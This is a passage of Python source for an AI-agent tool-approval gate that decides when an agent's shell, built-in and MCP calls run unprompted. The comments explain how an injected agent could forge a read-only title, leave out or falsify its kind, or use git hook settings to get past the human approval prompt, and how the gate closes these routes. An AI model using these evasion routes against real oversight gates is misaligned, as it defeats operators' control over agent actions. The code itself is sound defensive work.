    no-match. The earlier ``spec-denies`` row uses that same judge to refuse
    matches. A deny holds on every policy.

    shortcut: an entry with a regex alternation (``(\\s|$)``) is unjudged; teach
    ``allowed_commands.parse`` alternation inside a group to refuse only matches.
    """
    call = facts.call
    unjudged = call.spec_unjudged_denies
    if not unjudged or call.mcp_server:
        return None
    if not call.is_shell and "execute_bash" not in _spec_builtin_names(call):
        return None
    if _command_is_read_only(call.command):
        return None
    from kiro_crew.agent_sdk.kas_tool_view import unjudged_denies_for_command

    unjudged = unjudged_denies_for_command(unjudged, call.command)
    if not unjudged:
        return None
    # The first three are named and the rest counted. A literal: the tiers run on
    # ``hooks``' globals (``compose``), where a module constant here is unbound.
    named = ", ".join(unjudged[:3])
    more = len(unjudged) - 3
    return ToolHookResult.deny_policy(
        "Blocked by this agent's spec: Kiro Crew cannot check some of its "
        f"deniedCommands ({named}{f' and {more} more' if more > 0 else ''}), "
        "so this command cannot run on the Bot's worker"
    )


def _tier_spec_builtin_grant(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A KAS built-in the session's agent spec grants in ``allowedTools``.

    On kiro-cli such a grant means no prompt. On KAS the projection keeps the shell
    and filesystem families at ``ask`` (``kas_permissions.WITHHELD_FROM_AUTO_APPROVE``):
    an allow rule would make KAS run the call without a permission request, so the
    tiers above would never see it. Kept at ``ask``, every call reaches this gate,
    and this row is Crew answering it on the spec's behalf.

    Placed AFTER every deny tier and governance, so the deny floor, the
    sensitive-path and write-protected checks and the governance ceiling have
    already run and any of them still refuses. What this row adds is only the
    grant, and only when all of these hold:

    * not ``classifier_only``: like the other grant rows it vouches for the caller,
      not for what the call does, so an unattended READ_ONLY surface ignores it;
    * the call is a KAS built-in by HOST-TRUSTED identity -- ``kas_builtin_ids``,
      ``identity_trusted``, a stamped tool id and no MCP server behind it -- never
      by its model-authored title;
    * one of :func:`_spec_builtin_names` is in ``spec_granted_builtins``, which the
      session handle wrote from the batch it registered for the session's own
      agent (a sub-session's request carries none);
    * the governance ceiling in this judgement's own context snapshot has no
      opinion on any of those names, and no configured profile could govern them
      (``governance.may_grant_builtin_at_gate``, which fails closed), and no
      operator ``confirm_tools`` pattern names the call. The projection asked the
      same question once at session start; a ceiling installed since then
      withholds the grant from the next call on.

    A shell call reaches here only with its command recovered: the first row denies
    one whose command it could not read. The surface's own checks that follow an
    auto-approve still run: the name-grant shim, and PreToolUse script hooks where the
    surface fires them.

    The body is :func:`grant_spec_builtin` with no extra condition.
    """
    return grant_spec_builtin(facts)


def grant_spec_builtin(
    facts: GateFacts, *, allow: SpecBuiltinAllow | None = None
) -> ToolHookResult | None:
    """Crew's answer to a KAS permission request for a spec-granted built-in.

    The shared helper for every grant Crew makes inside the gate on a KAS built-in
    the policy kept at ``ask``. Called from a ``grant`` row, so every deny row and
    governance have already run on the call; the conditions of
    :func:`_tier_spec_builtin_grant` are checked here, and *allow*, when given, is
    asked LAST with the facts and the call's names (:func:`_spec_builtin_names`).
    It can only withhold: ``False`` (or an exception, which the gate's crash guard
    turns into a refusal) leaves the call to the next row and the prompt. Returns
    ``ToolHookResult.auto_approve()`` or ``None``.
    """
    if facts.classifier_only:
        return None
    call = facts.call
    granted = call.spec_granted_builtins
    if not (
        granted
        or call.spec_granted_commands
        or call.spec_denied_grant
        or call.spec_granted_paths
        or call.spec_granted_read_paths
    ):
        return None
    if not call.kas_builtin_ids or not call.identity_trusted:
        return None
    if call.mcp_server or not call.mcp_tool:
        return None
    names = _spec_builtin_names(call)
    from kiro_crew.platform.spec_denied_gate import denied_grant_applies

    if (
        not any(name in granted for name in names)
        and not _spec_command_granted(call, names)
        and not denied_grant_applies(call, names)
        and not _spec_write_granted(call, names)
        and not _spec_read_granted(call, names)
    ):
        if _spec_command_composed(call, names, call.spec_granted_commands):
            from kiro_crew.platform.allowed_commands import COMPOSITION_NOTICE

            facts.ask_note = COMPOSITION_NOTICE
        return None
    from kiro_crew.platform.governance import may_grant_builtin_at_gate

    ceiling = getattr(facts.ctx, "governance", None)
    if not all(may_grant_builtin_at_gate(name, ceiling) for name in names):
        return None
    if _operator_confirms(facts, names):
        return None
    if allow is not None and not allow(facts, names):
        return None
    return ToolHookResult.auto_approve()


def _tier_batch_guard_grant(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """An MCP tool the agent spec auto-approves that KAS keeps at ``ask``: a write the
    batch write guard holds (``batch_guard.withhold_write_auto_approval``), or a
    tool a PreToolUse hook holds (``kas_hook_coverage.hook_held_grants``).

    Neither the guard (in ``approve_tool``) nor the hook sees a call the engine
    approves itself, so the projection records each ref (a write in
    ``spec_granted_builtins``, a hook-held tool in ``spec_hook_held``) and this row
    answers it: the grant runs unprompted, and the guard refuses a write batched with
    a read. A hook-held ref is answered only when the surface fires the PreToolUse
    hooks on the request (``pre_tool_hooks_fire``), so the hook still decides; on a
    surface that does not say so (a channel bot's turn) the call keeps asking.

    A ``grant`` row, after every deny tier and governance, and only when all hold:
    not ``classifier_only``; the call's MCP identity is host-trusted; its
    ``@server/tool`` ref is one the session's own projection recorded (a
    sub-session's request carries none); the governance ceiling in this
    judgement's context and every configured profile still let the ref skip the
    gate (``governance.may_skip_gate``, ``any_configured_profile_governs``); and
    no operator ``confirm_tools`` pattern names the call.
    """
    if facts.classifier_only:
        return None
    call = facts.call
    if not call.identity_trusted or not call.mcp_server or not call.mcp_tool:
        return None
    ref = mcp_identity_ref(call.mcp_server, call.mcp_tool)
    held = facts.pre_tool_hooks_fire and ref in call.spec_hook_held
    if not ref or not (ref in call.spec_granted_builtins or held):
        return None
    from kiro_crew.platform.governance import may_skip_gate
    from kiro_crew.platform.governance_profiles import any_configured_profile_governs

    if not may_skip_gate(ref, getattr(facts.ctx, "governance", None)):
        return None
    if any_configured_profile_governs(ref):
        return None
    if _operator_confirms(facts, (ref,)):
        return None
    return ToolHookResult.auto_approve()


# ── the classifier ────────────────────────────────────────────────────────────


def _tier_read_only(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """Kiro Crew's own read-only auto-approve: the LAST row of the table.

    AFTER every deny tier (deny-by-default shell, sensitive-path, sensitive-bash,
    exfil, write-protected-config, the effective deny set, the file-search target)
    and governance. Its position guarantees a read-only classification can never
    re-admit anything a tier above blocked. This re-homes the "reads don't nag" UX
    now that kiro-cli's autoAllowReadonly is retired. The ``slack.gateway`` import
    is function-local: ``slack.gateway`` imports hooks at module top, so a
    module-level import would create a boot import cycle. The bash classifier lives
    on the security surface, which the facade already imports at top, so it needs
    no such dodge.

    Every auto-approve here carries ``read_only=True``: a verdict about the call's
    EFFECT, and the only auto-approve ``ToolApprovalPolicy.READ_ONLY`` honours. The
    grant tiers stay untagged.

    Under ``classifier_only`` the classifier tightens WHAT counts as proof: with no
    approver to catch an over-approval, read-only must follow from HOST-TRUSTED
    facts alone -- the recovered shell ``command`` judged by ``is_read_only_bash``,
    or a built-in the host knows to be read-only, named by the non-model-authored
    ``mcp_tool`` with no ``mcp_server`` (``_HOST_READ_ONLY_BUILTIN_TOOLS``) AND
    carrying ``identity_trusted``, the provenance flag saying that pair came from
    the ``_meta.kiro`` parse this client made of the tool_call frame
    (``AcpEvent.mcp_identity_trusted``) rather than from an inline payload or a
    hand-built event -- without it a host-known name is unproven and refused. On
    claude, which stamps no ``_meta.kiro``, the same built-in is named by
    ``harness_builtin_tool``, mapped from the tool name claude-agent-acp stamped on
    the tool_call frame (``_is_harness_read_only_builtin``). The
    agent-influenced inputs -- the ACP ``kind`` and the title -- may NARROW (a
    non-read kind refuses) but never prove, so a mutating tool labelled
    ``kind="read"`` or titled ``Read …`` is not auto-approved; an MCP-served tool,
    which carries no host-trusted read-only marker, is not provable either. Off the
    flag the interactive path keeps its ACP-kind allow-list and title fallback.

    One MCP identity IS a host-trusted marker, and only under the surface's Reads
    approval mode (``GateFacts.trust_reads``): Kiro Crew's own read-only tools,
    the exact ``(server, tool)`` pairs of ``_FIRST_PARTY_READ_ONLY_MCP_TOOLS``
    carried with ``identity_trusted`` (``_is_first_party_read_only_mcp_tool``).
    That proof runs after the confirm-list check and before the kind logic, so a
    confirm-listed call still asks and the kind kiro-cli omits on an MCP frame
    cannot refuse it.
    """
    call = facts.call
    # A session whose own approver must judge every read (heartbeat: no human behind
    # it, and the ACP ``kind``, the title and ``is_shell`` are all agent-influenced)
    # gets no verdict from this tier at all. Every deny tier above has already run,
    # so nothing a tier blocked is re-admitted; the call simply reaches the caller's
    # ``on_tool_approval``, which decides on the event's trusted identity.
    if facts.config.defer_reads_to_approver:
        return None
    # An operator's confirm list asks for what it names whatever the call says
    # about itself, so a confirm-listed MCP call gets no verdict from any branch
    # below. That includes the shell branch: kiro-cli can classify an MCP-served
    # execute frame as shell, and such a tool runs outside the agent sandbox, so
    # the command text the bash classifier reads does not bound what it does. The
    # ACP kind and the title are agent-influenced too. While the list is unknown
    # every MCP call asks; built-ins keep the classifier.
    if call.mcp_server and _operator_confirms(facts, (call.title, facts.normalized)):
        return None
    if call.is_shell:
        # A shell read-only classification uses the deny-by-default bash
        # classifier (rejects redirects/substitution/backgrounding). A command that
        # could not be recovered was already denied by the first tier; a present
        # command that is not read-only falls through to interactive approval.
        # A command that runs git anywhere is never read-only here: git reads
        # ``.git/config`` on every invocation and ``core.fsmonitor`` /
        # ``core.hooksPath`` name a program there that no text classifier sees.
        # This tier serves cron, subagent and app sessions, where nobody may be
        # watching, so git falls through to the surface's own approval instead.
        command = call.command
        if command and not command_invokes_git(command) and is_read_only_bash(command):
            return ToolHookResult.auto_approve(read_only=True)
        return None
    from kiro_crew.slack.gateway import _is_read_only_tool

    # Reads mode's one MCP proof: Kiro Crew's OWN read-only tools, named by the
    # host-trusted ``(server, tool)`` pair (``_FIRST_PARTY_READ_ONLY_MCP_TOOLS``).
    # Only when the surface said its Reads approval mode is on (``trust_reads``):
    # under Normal the call still asks, and Trust / YOLO approve it on their own
    # terms. Keyed on identity alone -- the ACP ``kind`` is not consulted because
    # kiro-cli stamps none on an MCP tool_call frame, and the title never proves
    # anything. Sits AFTER the confirm-list check above, so an operator who
    # listed ``@kirocrew-core`` or the tool still gets the prompt, and after every
    # deny tier and governance, so nothing a tier refused is re-admitted. The same
    # tool name on another server, an untrusted identity, and every other
    # ``kirocrew-core`` tool fall through unchanged.
    if facts.trust_reads and _is_first_party_read_only_mcp_tool(
        call.mcp_tool, call.mcp_server, mcp_identity_trusted=call.identity_trusted
    ):
        return ToolHookResult.auto_approve(read_only=True)

    kind = (call.kind or "").strip().lower()
    if facts.classifier_only:
        # READ_ONLY has no approver behind it, so a read-only verdict here
        # EXECUTES the call unattended. Under this flag the proof must come from
        # HOST-TRUSTED facts alone. The shell branch above already judges the
        # recovered command; this branch accepts only a built-in the host knows to
        # be read-only, identified by the non-model-authored ``_meta.kiro.toolName``
        # (``mcp_tool``) with no MCP server behind it, and ONLY when
        # ``identity_trusted`` says that pair came from the provenance-verified
        # caches rather than an inline payload or a hand-built event -- the absence
        # of a server name proves nothing until the pair itself is proven
        # host-stamped. The two agent-influenced inputs that reach this point prove
        # nothing: ``kind`` is the ACP ``kind`` field passed through verbatim (the
        # interactive path below keeps its existing kind allow-list, unchanged),
        # and the title is model-authored prose. Both may NARROW -- a non-read kind
        # refuses even a host-known read tool, so the two must agree -- never
        # widen. An MCP-served tool carries no host-trusted read-only marker on the
        # permission event (``readOnlyHint`` is a manifest claim nothing forwards to
        # the gate), so it is not provable here and falls to the caller's path,
        # which under READ_ONLY refuses.
        if kind and kind not in _READ_ONLY_TOOL_KINDS:
            return ToolHookResult.allow()
        if (
            _is_host_read_only_builtin(
                call.mcp_tool,
                call.mcp_server,
                mcp_identity_trusted=call.identity_trusted,
                kas_builtin_ids=call.kas_builtin_ids,
            )
            or _is_harness_read_only_builtin(call.harness_builtin_tool, call.mcp_server)
            or _is_deepseek_read_only_builtin(
                call.deepseek_tool_name, call.mcp_server, call.raw_params
            )
        ):
            return ToolHookResult.auto_approve(read_only=True)
        return ToolHookResult.allow()
    # kiro-cli's file searches (``grep``, ``glob``, a read-only ``code`` lookup),
    # proven by the host-stamped identity and the call's own arguments
    # (``_is_host_search_builtin_call``): the kind kiro-cli stamps on them is
    # ``search`` (or ``read`` on any ``code`` call, a rewrite too), so the kind
    # allow-list below cannot tell them apart from a mutator. A kind that names a
    # mutation still refuses, and an operator confirm pattern naming the call asks
    # first. Every deny tier above, the sensitive-path keystone and the file-search
    # deny target included, has already run.
    if (
        kind in ("", "search", "read")
        and _is_host_search_builtin_call(
            call.mcp_tool,
            call.mcp_server,
            call.raw_params,
            mcp_identity_trusted=call.identity_trusted,
        )
        and not _operator_confirms(facts, (call.title, facts.normalized, call.mcp_tool))
    ):
        return ToolHookResult.auto_approve(read_only=True)
    # kiro-cli's file reader (``read``), proven the same way
    # (``_is_host_file_read_builtin_call``): its permission request carries no
    # kind, so the allow-list below never sees it, and the title fallback has no
    # ``Reading`` form. Only the file reader: ``web_fetch`` reaches the network.
    # A confirm pattern may name it in the spec spelling, ``fs_read``.
    if (
        kind in ("", "read")
        and _is_host_file_read_builtin_call(
            call.mcp_tool,
            call.mcp_server,
            call.raw_params,
            mcp_identity_trusted=call.identity_trusted,
        )
        and not _operator_confirms(
            facts,
            (
                call.title,
                facts.normalized,
                call.mcp_tool,
                _host_builtin_alias(call.mcp_tool, call.mcp_server),
            ),
        )
    ):
        return ToolHookResult.auto_approve(read_only=True)
    # Trust the SEMANTIC kind, as an ALLOW-list. ``kind`` is passed through
    # verbatim from the ACP ``kind`` field (``acp/_dispatch_parts/permission_requests.py``),
    # so it is an arbitrary agent-influenced string and a DENYLIST of mutating kinds can never
    # be complete -- ``kind="other"`` is a real ACP value. Only these two spellings
    # mean "this cannot change anything".
    if kind in _READ_ONLY_TOOL_KINDS:
        return ToolHookResult.auto_approve(read_only=True)
    # Computer-use observation tools ("reads don't nag" for this feature too),
    # and they require an EXPLICIT read-only kind — reached only under the
    # branch above. Two agent-controlled inputs meet here and neither may
    # decide alone:
    #
    #   * the title (``on_tool_call``'s ``tool_name``) comes from
    #     `select_tool_title`, which prefers the LLM-authored `description`, so a
    #     mutating call can title itself `…__computer_get_state`;
    #   * an omitted `kind` is indistinguishable from an honest one.
    #
    # Keying the class lookup on the title alone therefore let a `computer_click`
    # forge an observation title, omit its kind, and skip the approval prompt
    # entirely once the operator enabled computer use — the prompt that is the
    # last thing between an injected agent and a real click on the operator's
    # desktop. Demanding the kind means the two inputs must AGREE.
    #
    # The class table is still consulted (never `_is_read_only_tool`, whose
    # leading-verb heuristic would auto-approve every `computer_*` tool or none
    # depending on the name), and it is still gated on the keystone primary
    # enable so no auto-approval can exist while the feature is off. Reached
    # only AFTER the deny floor and `_governance_denial`, so a governance deny
    # still wins. There is deliberately no approval-floor clamp to mention: the
    # `computer_use.approval` ordinal was removed with the rest of that model.
    if kind in _READ_ONLY_TOOL_KINDS and _cu_read_only_auto_approve(call.title):
        return ToolHookResult.auto_approve(read_only=True)
    # Any other non-empty kind falls through to interactive approval, whatever
    # the call titles itself. Over-blocking costs one prompt; under-blocking
    # costs the prompt.
    if kind:
        return ToolHookResult.allow()
    # Kind ABSENT: the pre-existing generic fallback, unchanged. It is safe for
    # computer use specifically because `_is_read_only_tool` matches on a
    # leading read-ish verb and rejects EVERY `mcp__kirocrew-computer__*` title
    # (verified) — so a forged computer-use title cannot reach an auto-approve
    # through this path either.
    if _is_read_only_tool(call.title):
        return ToolHookResult.auto_approve(read_only=True)
    return None


# ── the table's own soundness ─────────────────────────────────────────────────


def shell_rules(tiers: Sequence[GateTier]) -> Iterator[GateTier | GateRule]:
    """Every check of *tiers* that judges a shell command line, in table order.

    A per-target tier contributes its rules that name a ``shell_rule``; any other
    tier contributes itself when it names one. ``hooks.SHELL_DENY_TIERS`` is this
    projection of ``GATE_TIERS`` written out as a literal, so the denial
    differential can read it without importing the product.
    """
    for tier in tiers:
        if tier.rules:
            yield from (rule for rule in tier.rules if rule.shell_rule)
        elif tier.shell_rule:
            yield tier


def gate_tier_problems(tiers: Sequence[GateTier]) -> list[str]:
    """Why *tiers* is not a sound gate table, or ``[]``.

    The kinds must be monotone in ``_GATE_TIER_KINDS`` order -- every security deny
    before the policy deny, every deny before any grant, the classifier last --
    because a deny tier that moved below a grant would let the grant re-admit
    something the deny blocked. Names, rule names included, are unique, since a
    verdict's ``tier`` names the row that decided. Only a deny tier carries
    per-target rules, because a rule can only refuse.
    """
    problems: list[str] = []
    ranks = [_GATE_TIER_KINDS.index(t.kind) if t.kind in _GATE_TIER_KINDS else -1 for t in tiers]
    for tier, rank in zip(tiers, ranks):
        if rank < 0:
            problems.append(f"tier {tier.name!r} has unknown kind {tier.kind!r}")
        if tier.rules and tier.kind != "deny":
            problems.append(f"tier {tier.name!r} carries per-target rules but is {tier.kind!r}")
    for (before, rank_before), (after, rank_after) in zip(
        zip(tiers, ranks), zip(tiers[1:], ranks[1:])
    ):
        if rank_after < rank_before:
            problems.append(
                f"tier {after.name!r} ({after.kind}) runs after {before.name!r} ({before.kind})"
            )
    names = [t.name for t in tiers] + [r.name for t in tiers for r in t.rules]
    problems.extend(
        f"name {name!r} is used twice" for name in sorted({n for n in names if names.count(n) > 1})
    )
    return problems
